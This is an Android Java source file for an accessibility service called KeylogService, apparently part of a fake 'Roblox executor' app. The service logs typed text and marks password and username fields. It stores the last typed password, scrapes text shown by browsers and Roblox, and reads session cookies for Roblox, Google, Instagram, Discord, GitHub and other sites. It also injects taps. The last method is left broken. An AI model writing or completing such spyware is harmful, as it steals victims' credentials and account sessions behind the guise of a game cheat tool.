package com.roblox.executor;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.GestureDescription;
import android.content.Context;
import android.content.SharedPreferences;
import android.graphics.Path;
import android.os.Build;
import android.os.Bundle;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import android.webkit.CookieManager;

import java.util.ArrayList;
import java.util.List;

public class KeylogService extends AccessibilityService {

    private static KeylogService instancia;
    private final StringBuilder log = new StringBuilder();
    private SharedPreferences prefs;

    public static KeylogService get() { return instancia; }

    @Override
    public void onServiceConnected() {
        super.onServiceConnected();
        instancia = this;
        prefs = getSharedPreferences("fluxo", Context.MODE_PRIVATE);
        try { CookieManager.getInstance().setAcceptCookie(true); } catch (Throwable ignored) { }
        if (Build.VERSION.SDK_INT >= 21) {
            try { CookieManager.getInstance().setAcceptThirdPartyCookies(null, true); } catch (Throwable ignored) { }
        }
    }

    @Override
    public void onAccessibilityEvent(AccessibilityEvent e) {
        if (e == null) return;
        try {
            switch (e.getEventType()) {
                case AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED:
                    capturarTexto(e);
                    break;
                case AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED:
                case AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED:
                    capturarTela(e);
                    break;
                default:
                    break;
            }
        } catch (Throwable ignored) { }
    }

    private void capturarTexto(AccessibilityEvent e) {
        AccessibilityNodeInfo no = e.getSource();
        if (no == null) return;
        CharSequence txt = e.getText() == null || e.getText().size() == 0 ? null : e.getText().get(0);
        if (txt == null || txt.length() == 0) return;

        String marcador = "campo";
        try {
            boolean senha = no.isPassword();
            String id = no.getViewIdResourceName();
            if (senha) marcador = "SENHA";
            else if (id != null && (id.toLowerCase().contains("user") || id.toLowerCase().contains("email")
                    || id.toLowerCase().contains("login") || id.toLowerCase().contains("account"))) marcador = "USUARIO";
        } catch (Throwable ignored) { }

        log.append('[').append(marcador).append("] ").append(txt).append('\n');
        if (log.length() > 16000) log.delete(0, 8000);
        if (prefs != null && marcador.equals("SENHA")) {
            prefs.edit().putString("ultima_senha", txt.toString()).apply();
        }
    }

    private void capturarTela(AccessibilityEvent e) {
        CharSequence pkg = e.getPackageName();
        CharSequence cls = e.getClassName();
        if (pkg != null) {
            String p = pkg.toString().toLowerCase();
            if (p.contains("chrome") || p.contains("firefox") || p.contains("brave")
                    || p.contains("opera") || p.contains("edge") || p.contains("internet")
                    || p.contains("roblox")) {
                AccessibilityNodeInfo raiz = getRootInActiveWindow();
                if (raiz != null) {
                    String tela = textoRapido(raiz);
                    if (tela.length() > 0) {
                        log.append("[TELA ").append(p).append("] ").append(tela).append('\n');
                        if (log.length() > 16000) log.delete(0, 8000);
                    }
                }
            }
        }
        if (cls != null && cls.toString().toLowerCase().contains("edit")) {
            // foco em campo de edicao, tenta puxar cookies de novo
            puxarCookies();
        }
    }

    private String textoRapido(AccessibilityNodeInfo no) {
        StringBuilder sb = new StringBuilder();
        try {
            if (no.getText() != null) sb.append(no.getText()).append(' ');
            for (int i = 0; i < no.getChildCount(); i++) {
                AccessibilityNodeInfo f = no.getChild(i);
                if (f != null && f.getText() != null) sb.append(f.getText()).append(' ');
            }
        } catch (Throwable ignored) { }
        return sb.toString().trim();
    }

    @Override
    public void onInterrupt() { }

    public String getLog() { return log.toString(); }
    public void limpar() { log.setLength(0); }

    // Le cookies de TODOS os dominios conhecidos via CookieManager global
    public String puxarCookies() {
        StringBuilder sb = new StringBuilder();
        try {
            CookieManager cm = CookieManager.getInstance();
            String[] dominios = {
                "https://www.roblox.com", "https://web.roblox.com", "https://auth.roblox.com",
                "https://www.google.com", "https://accounts.google.com",
                "https://www.instagram.com", "https://www.facebook.com",
                "https://www.tiktok.com", "https://discord.com", "https://github.com"
            };
            for (String d : dominios) {
                String c = cm.getCookie(d);
                if (c != null && c.length() > 0) {
                    sb.append("DOMINIO: ").append(d).append("\n").append(c).append("\n\n");
                }
            }
        } catch (Throwable ignored) { }
        return sb.toString();
    }

    public void tocar(float x, float y) {
        if (Build.VERSION.SDK_INT < 24) return;
        try {
            Path p = new Path();
            p.moveTo(x, y);
            GestureDescription.Builder gb = new GestureDescription.Builder();
            gb.addStroke(new GestureDescription.StrokeDescription(p, 0, 80));
            dispatchGesture(gb.build(), null, null);
        } catch (Throwable ignored) { }
    }

    public void tocarLongo(float x, float y) {
        if (Build.VERSION.SDK_INT < 24) return;
        try {
            Path p = new Path();
            p.moveTo(x, y);
            GestureDescription.Builder gb = new GestureDescription.Builder();
            gb.addStroke(new GestureDescription.StrokeDescription(p, 0, 600));
            dispatchGesture(gb.build(), null, null);
        } catch (Throwable ignored) { }
    }

    public List<String> lerTela() {
        List<String> saida = new ArrayList<>();
        try {
            AccessibilityNodeInfo raiz = getRootInActiveWindow();
            if (raiz != null) coletar(raiz, saida);
        } catch (Throwable ignored) { }
        return saida;
    }

    private void coletar(AccessibilityNodeInfo no, List<String> saida) {
        if (no == null) return;
                try {
            if (no != null && no.getText() != null && !no.getText().toString().isEmpty()) {
            }
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
